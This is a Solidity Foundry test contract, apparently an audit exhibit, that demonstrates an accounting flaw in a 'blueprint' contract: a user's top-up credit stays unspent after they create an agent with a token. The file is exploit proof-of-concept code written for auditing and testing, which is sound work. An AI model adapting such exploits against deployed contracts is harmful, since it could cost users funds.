// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_511_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address alice = address(0xA11CE1);
        _victim(alice);
        _protocol(address(blueprint));

        _setup();

        uint256 topUpAmt = 1e30;
        mockToken.mint(alice, topUpAmt + 1000e18);

        vm.startPrank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), topUpAmt);
        assertEq(blueprint.userTopUpMp(alice, address(mockToken)), topUpAmt, "credit not recorded");
        vm.stopPrank();

        bytes32 pid = keccak256("proj-alice");
        vm.prank(alice);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));

        // Harmful outcome: the credited top-up balance is never consumed/used
        assertEq(
            blueprint.userTopUpMp(alice, address(mockToken)),
            topUpAmt,
            "credit was consumed"
        );
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
    }
}
